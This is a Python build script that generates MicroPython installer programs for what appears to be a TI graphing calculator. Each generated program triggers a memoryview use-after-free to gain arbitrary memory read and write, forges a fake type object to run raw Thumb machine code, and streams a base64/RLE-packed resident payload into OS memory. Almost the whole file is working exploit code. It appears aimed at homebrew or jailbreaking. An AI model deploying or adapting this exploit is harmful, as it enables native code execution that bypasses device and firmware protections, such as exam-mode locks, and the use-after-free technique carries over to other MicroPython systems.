#!/usr/bin/env python3
"""Build a device Python AppVar that executes a raw Thumb payload via the
memoryview-UAF fake-type call harness and prints selected result words.
Large payloads are embedded base64-encoded so the Python source stays under
the 16-bit AppVar length limit.

The harness saves and restores every byte it borrows from the Python heap so
that quitting the Python app does not corrupt MicroPython state.
"""
import base64, pathlib, textwrap

_B64_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

def _rle_encode(data):
    """Token 0..127: literal run len token+1; 128..254: repeat next byte token-125 times."""
    out = bytearray()
    i = 0
    n = len(data)
    while i < n:
        run = 1
        while i + run < n and data[i + run] == data[i] and run < 129:
            run += 1
        if run >= 3:
            out.append(0x80 + run - 3)
            out.append(data[i])
            i += run
        else:
            lit = bytearray()
            while i < n and len(lit) < 128:
                run = 1
                while i + run < n and data[i + run] == data[i] and run < 129:
                    run += 1
                if run >= 3:
                    break
                lit.append(data[i])
                i += 1
            out.append(len(lit) - 1)
            out += lit
    return bytes(out)

def build(name, binpath, results=None, extra_print_code=""):
    code = pathlib.Path(binpath).read_bytes()
    packed = _rle_encode(code)
    b64 = base64.b64encode(packed).decode('ascii')
    rp = ""
    if results:
        for off, label in results:
            rp += f'print("{name} {label}=%08X" % (blob[{off}]|(blob[{off+1}]<<8)|(blob[{off+2}]<<16)|(blob[{off+3}]<<24)))\n'
    body = f'''blob=CODE
bd = read32(id(blob) + 12)
victim = bytearray(4)
vh = id(victim)
vt = read32(vh)
mtt = read32(vt)
fake = bytearray(64)
fd = read32(id(fake) + 12)
w32(fake, 0, mtt)
w32(fake, 0x10, bd | 1)
write32(vh, fd)
ret = 0
try:
    ret = victim()
finally:
    write32(vh, vt)
print("{name} ret=%08X" % (ret & 0xffffffff))
{rp}{extra_print_code}'''
    body_indented = textwrap.indent(body, '    ')
    py = f'''# {name} - stable dev harness for raw Thumb payload (base64)
import gc, ti_system
try: del blob
except Exception: pass
try: del CODE
except Exception: pass
try: del _B64
except Exception: pass
gc.collect()
mv=None; arb=None; orig_hdr=None
def trigger():
    global mv, arb, orig_hdr
    gc.collect()
    ba=bytearray(16); mv=memoryview(ba); ba.extend(b"A"*64); arb=bytearray(8)
    orig_hdr=[mv[i] for i in range(16)]
def set_ptr(addr, length):
    for i in range(4): mv[8+i]=(length>>(8*i))&0xff
    for i in range(4): mv[12+i]=(addr>>(8*i))&0xff
def read32(addr):
    set_ptr(addr,4)
    return arb[0]|(arb[1]<<8)|(arb[2]<<16)|(arb[3]<<24)
def write32(addr,v):
    set_ptr(addr,4)
    for i in range(4): arb[i]=(v>>(8*i))&0xff
def w32(ba,off,v):
    for i in range(4): ba[off+i]=(v>>(8*i))&0xff
_B64="{b64}"
def _dec(s):
    t=[-1]*128
    a="{_B64_ALPHABET}"
    for i in range(64): t[ord(a[i])]=i
    out=bytearray()
    acc=0; nb=0
    st=0; need=0; run=0
    for ch in s:
        v=t[ord(ch)]
        if v<0: break
        acc=(acc<<6)|v; nb+=6
        while nb>=8:
            nb-=8; b=(acc>>nb)&0xff; acc&=(1<<nb)-1
            if st==0:
                if b<128: st=1; need=b+1
                else: st=2; run=b-125
            elif st==1:
                out.append(b); need-=1
                if need==0: st=0
            else:
                out.extend(bytes([b])*run); st=0
    return out
CODE=_dec(_B64)
_B64=None
gc.collect()
try:
    trigger()
{body_indented}
finally:
    if orig_hdr is not None:
        for _i in range(16): mv[_i]=orig_hdr[_i]
    try: del blob
    except Exception: pass
    try: del CODE
    except Exception: pass
    try: del _B64
    except Exception: pass
    try: del fake
    except Exception: pass
    try: del victim
    except Exception: pass
    try: del mv
    except Exception: pass
    try: del arb
    except Exception: pass
    try: del orig_hdr
    except Exception: pass
    gc.collect()
'''
    pathlib.Path(name + '.py').write_text(py)
    print(name, 'payload', len(code), 'bytes; source', len(py), 'bytes')


def build_direct(name, resident_bin, alloc_bin, post_off, handle_off, mark_off,
                 alloc_results_off):
    """Low-memory installer. A tiny Thumb stage frees the previous resident and
    allocates the new one; Python streams the RLE/base64 resident directly into
    that OS allocation with the memoryview primitive (no big bytearray), then
    calls the resident's own post_install entry."""
    code = pathlib.Path(resident_bin).read_bytes()
    packed = _rle_encode(code)
    b64 = base64.b64encode(packed).decode('ascii')
    alloc = pathlib.Path(alloc_bin).read_bytes()
    a64 = base64.b64encode(alloc).decode('ascii')
    py = f'''# {name} - low-memory direct installer (RLE/base64 streamed to OS RAM)
import gc, ti_system
try: del blob, CODE, _B64, S1, _A64
except Exception: pass
gc.collect()
mv=None; arb=None; orig_hdr=None
def trigger():
    global mv, arb, orig_hdr
    gc.collect()
    ba=bytearray(16); mv=memoryview(ba); ba.extend(b"A"*64); arb=bytearray(8)
    orig_hdr=[mv[i] for i in range(16)]
def set_ptr(addr, length):
    for i in range(4): mv[8+i]=(length>>(8*i))&0xff
    for i in range(4): mv[12+i]=(addr>>(8*i))&0xff
def read32(addr):
    set_ptr(addr,4)
    return arb[0]|(arb[1]<<8)|(arb[2]<<16)|(arb[3]<<24)
def write32(addr,v):
    set_ptr(addr,4)
    for i in range(4): arb[i]=(v>>(8*i))&0xff
def w32(ba,off,v):
    for i in range(4): ba[off+i]=(v>>(8*i))&0xff
_A64="{a64}"
def _dec_small(s):
    t=[-1]*128
    a="{_B64_ALPHABET}"
    for i in range(64): t[ord(a[i])]=i
    out=bytearray()
    acc=0; nb=0
    for ch in s:
        v=t[ord(ch)]
        if v<0: break
        acc=(acc<<6)|v; nb+=6
        if nb>=8:
            nb-=8; out.append((acc>>nb)&0xff); acc&=(1<<nb)-1
    return out
S1=_dec_small(_A64)
_A64=None
_B64="{b64}"
try:
    trigger()
    blob=S1
    bd=read32(id(blob)+12)
    victim=bytearray(4)
    vh=id(victim)
    vt=read32(vh)
    mtt=read32(vt)
    fake=bytearray(64)
    fd=read32(id(fake)+12)
    w32(fake,0,mtt)
    w32(fake,0x10,bd|1)
    write32(vh,fd)
    ret1=victim()
    ao={alloc_results_off}
    handle=blob[ao]|(blob[ao+1]<<8)|(blob[ao+2]<<16)|(blob[ao+3]<<24)
    base=blob[ao+4]|(blob[ao+5]<<8)|(blob[ao+6]<<16)|(blob[ao+7]<<24)
    if base:
        t=[-1]*128
        a="{_B64_ALPHABET}"
        for i in range(64): t[ord(a[i])]=i
        set_ptr(base, {len(code)})
        idx=0; acc=0; nb=0; st=0; need=0; run=0
        for ch in _B64:
            v=t[ord(ch)]
            if v<0: break
            acc=(acc<<6)|v; nb+=6
            while nb>=8:
                nb-=8; b=(acc>>nb)&0xff; acc&=(1<<nb)-1
                if st==0:
                    if b<128: st=1; need=b+1
                    else: st=2; run=b-125
                elif st==1:
                    arb[idx]=b; idx+=1; need-=1
                    if need==0: st=0
                else:
                    while run:
                        arb[idx]=b; idx+=1; run-=1
                    st=0
        write32(base+{handle_off}, handle)
        w32(fake,0x10,(base+{post_off})|1)
        ret2=victim()
        set_ptr(base+{mark_off},4)
        mark=arb[0]|(arb[1]<<8)|(arb[2]<<16)|(arb[3]<<24)
        print("{name} ret=%08X" % (ret2 & 0xffffffff))
        print("{name} handle=%08X" % (handle & 0xffffffff))
        print("{name} base=%08X" % (base & 0xffffffff))
        print("{name} mark=%08X" % (mark & 0xffffffff))
        print("{name} wrote=%d" % idx)
    else:
        print("{name} ret=%08X alloc failed" % (ret1 & 0xffffffff))
finally:
    try: write32(vh, vt)
    except Exception: pass
    if orig_hdr is not None:
        for _i in range(16): mv[_i]=orig_hdr[_i]
    try: del blob
    except Exception: pass
    try: del S1
    except Exception: pass
    try: del _B64
    except Exception: pass
    try: del _A64
    except Exception: pass
    try: del fake
    except Exception: pass
    try: del victim
    except Exception: pass
    try: del mv
    except Exception: pass
    try: del arb
    except Exception: pass
    try: del orig_hdr
    except Exception: pass
    gc.collect()
'''
    pathlib.Path(name + '.py').write_text(py)
    print(name, 'resident', len(code), 'bytes packed', len(packed),
          'source', len(py), 'bytes')




def build_embedded_source(name, resident, alloc_bin, post_off, handle_off,
                          mark_off, alloc_results_off):
    """Self-contained low-memory installer: RLE/base64 resident in source.

    Used on type-18 builds (7.1) where the resident is core-only and the loader
    runs apps from the archive; the source stays small enough for Python App RAM.
    """
    code = bytes(resident)
    packed = _rle_encode(code)
    b64 = base64.b64encode(packed).decode('ascii')
    a64 = base64.b64encode(bytes(alloc_bin)).decode('ascii')
    return f"""# {name} - self-contained low-memory installer (RLE/base64 streamed to OS RAM)
import gc, ti_system
try: del blob, CODE, _B64, S1, _A64
except Exception: pass
gc.collect()
mv=None; arb=None; orig_hdr=None
def trigger():
    global mv, arb, orig_hdr
    gc.collect()
    ba=bytearray(16); mv=memoryview(ba); ba.extend(b"A"*64); arb=bytearray(8)
    orig_hdr=[mv[i] for i in range(16)]
def set_ptr(addr, length):
    for i in range(4): mv[8+i]=(length>>(8*i))&0xff
    for i in range(4): mv[12+i]=(addr>>(8*i))&0xff
def read32(addr):
    set_ptr(addr,4)
    return arb[0]|(arb[1]<<8)|(arb[2]<<16)|(arb[3]<<24)
def write32(addr,v):
    set_ptr(addr,4)
    for i in range(4): arb[i]=(v>>(8*i))&0xff
def w32(ba,off,v):
    for i in range(4): ba[off+i]=(v>>(8*i))&0xff
_A64="{a64}"
def _dec_small(s):
    t=[-1]*128
    a="{_B64_ALPHABET}"
    for i in range(64): t[ord(a[i])]=i
    out=bytearray()
    acc=0; nb=0
    for ch in s:
        v=t[ord(ch)]
        if v<0: break
        acc=(acc<<6)|v; nb+=6
        if nb>=8:
            nb-=8; out.append((acc>>nb)&0xff); acc&=(1<<nb)-1
    return out
S1=_dec_small(_A64)
_A64=None
_R64="{b64}"
try:
    trigger()
    blob=S1
    bd=read32(id(blob)+12)
    victim=bytearray(4)
    vh=id(victim)
    vt=read32(vh)
    mtt=read32(vt)
    fake=bytearray(64)
    fd=read32(id(fake)+12)
    w32(fake,0,mtt)
    w32(fake,0x10,bd|1)
    write32(vh,fd)
    ret1=victim()
    ao={alloc_results_off}
    handle=blob[ao]|(blob[ao+1]<<8)|(blob[ao+2]<<16)|(blob[ao+3]<<24)
    base=blob[ao+4]|(blob[ao+5]<<8)|(blob[ao+6]<<16)|(blob[ao+7]<<24)
    if base:
        t=[-1]*128
        a="{_B64_ALPHABET}"
        for i in range(64): t[ord(a[i])]=i
        set_ptr(base, {len(code)})
        idx=0; acc=0; nb=0; st=0; need=0; run=0
        for ch in _R64:
            v=t[ord(ch)]
            if v<0: break
            acc=(acc<<6)|v; nb+=6
            while nb>=8:
                nb-=8; b=(acc>>nb)&0xff; acc&=(1<<nb)-1
                if st==0:
                    if b<128: st=1; need=b+1
                    else: st=2; run=b-125
                elif st==1:
                    arb[idx]=b; idx+=1; need-=1
                    if need==0: st=0
                else:
                    while run:
                        arb[idx]=b; idx+=1; run-=1
                    st=0
        write32(base+{handle_off}, handle)
        w32(fake,0x10,(base+{post_off})|1)
        ret2=victim()
        set_ptr(base+{mark_off},4)
        mark=arb[0]|(arb[1]<<8)|(arb[2]<<16)|(arb[3]<<24)
        print("{name} ret=%08X" % (ret2 & 0xffffffff))
        print("{name} handle=%08X" % (handle & 0xffffffff))
        print("{name} base=%08X" % (base & 0xffffffff))
        print("{name} mark=%08X" % (mark & 0xffffffff))
        print("{name} wrote=%d" % idx)
    else:
        print("{name} ret=%08X alloc failed" % (ret1 & 0xffffffff))
finally:
    try: write32(vh, vt)
    except Exception: pass
    if orig_hdr is not None:
        for _i in range(16): mv[_i]=orig_hdr[_i]
    for _n in ("blob","S1","_R64","_A64","fake","victim","mv","arb","orig_hdr"):
        try: exec("del " + _n)
        except Exception: pass
    gc.collect()
"""

def chunk_resident(resident, chunk_size=16000):
    code = bytes(resident)
    chunks = [code[i:i + chunk_size] for i in range(0, len(code), chunk_size)]
    if len(chunks) > 26:
        raise ValueError('too many payload chunks (max 26)')
    return [(f'evo{chr(ord("a") + i)}', chunk) for i, chunk in enumerate(chunks)]


def build_chunked_source(name, chunks, alloc_bin, post_off, handle_off, mark_off,
                         alloc_results_off):
    """Build the MicroPython installer source for a resident image."""
    a64 = base64.b64encode(bytes(alloc_bin)).decode('ascii')
    stream = ''
    off = 0
    for mod, chunk in chunks:
        stream += (
            f'        import {mod}\n'
            f'        b = {mod}.DATA\n'
            f'        set_ptr(base + {off}, {len(chunk)})\n'
            f'        for i in range({len(chunk)}):\n'
            f'            arb[i] = b[i]\n'
            f'        del b\n'
            f'        try: del {mod}\n'
            f'        except Exception: pass\n'
            f'        try: del sys.modules["{mod}"]\n'
            f'        except Exception: pass\n'
            f'        gc.collect()\n'
        )
        off += len(chunk)
    return f"""# {name} - low-memory chunked installer (data modules staged via send-appvar)
import gc, sys, ti_system
try: del blob, CODE, _B64, S1, _A64
except Exception: pass
gc.collect()
mv=None; arb=None; orig_hdr=None
def trigger():
    global mv, arb, orig_hdr
    gc.collect()
    ba=bytearray(16); mv=memoryview(ba); ba.extend(b"A"*64); arb=bytearray(8)
    orig_hdr=[mv[i] for i in range(16)]
def set_ptr(addr, length):
    for i in range(4): mv[8+i]=(length>>(8*i))&0xff
    for i in range(4): mv[12+i]=(addr>>(8*i))&0xff
def read32(addr):
    set_ptr(addr,4)
    return arb[0]|(arb[1]<<8)|(arb[2]<<16)|(arb[3]<<24)
def write32(addr,v):
    set_ptr(addr,4)
    for i in range(4): arb[i]=(v>>(8*i))&0xff
def w32(ba,off,v):
    for i in range(4): ba[off+i]=(v>>(8*i))&0xff
_A64="{a64}"
def _dec_small(s):
    t=[-1]*128
    a="{_B64_ALPHABET}"
    for i in range(64): t[ord(a[i])]=i
    out=bytearray()
    acc=0; nb=0
    for ch in s:
        v=t[ord(ch)]
        if v<0: break
        acc=(acc<<6)|v; nb+=6
        if nb>=8:
            nb-=8; out.append((acc>>nb)&0xff); acc&=(1<<nb)-1
    return out
S1=_dec_small(_A64)
_A64=None
try:
    trigger()
    blob=S1
    bd=read32(id(blob)+12)
    victim=bytearray(4)
    vh=id(victim)
    vt=read32(vh)
    mtt=read32(vt)
    fake=bytearray(64)
    fd=read32(id(fake)+12)
    w32(fake,0,mtt)
    w32(fake,0x10,bd|1)
    write32(vh,fd)
    ret1=victim()
    ao={alloc_results_off}
    handle=blob[ao]|(blob[ao+1]<<8)|(blob[ao+2]<<16)|(blob[ao+3]<<24)
    base=blob[ao+4]|(blob[ao+5]<<8)|(blob[ao+6]<<16)|(blob[ao+7]<<24)
    if base:
{stream}        write32(base+{handle_off}, handle)
        w32(fake,0x10,(base+{post_off})|1)
        ret2=victim()
        set_ptr(base+{mark_off},4)
        mark=arb[0]|(arb[1]<<8)|(arb[2]<<16)|(arb[3]<<24)
        print("{name} ret=%08X" % (ret2 & 0xffffffff))
        print("{name} handle=%08X" % (handle & 0xffffffff))
        print("{name} base=%08X" % (base & 0xffffffff))
        print("{name} mark=%08X" % (mark & 0xffffffff))
    else:
        print("{name} ret=%08X alloc failed" % (ret1 & 0xffffffff))
except ImportError as e:
    print("{name} MISSING DATA MODULE:", e)
    print("stage installer payload modules first")
finally:
    try: write32(vh, vt)
    except Exception: pass
    if orig_hdr is not None:
        for _i in range(16): mv[_i]=orig_hdr[_i]
    for _n in ("blob","S1","_B64","_A64","fake","victim","mv","arb","orig_hdr"):
        try: exec("del " + _n)
        except Exception: pass
    gc.collect()
"""
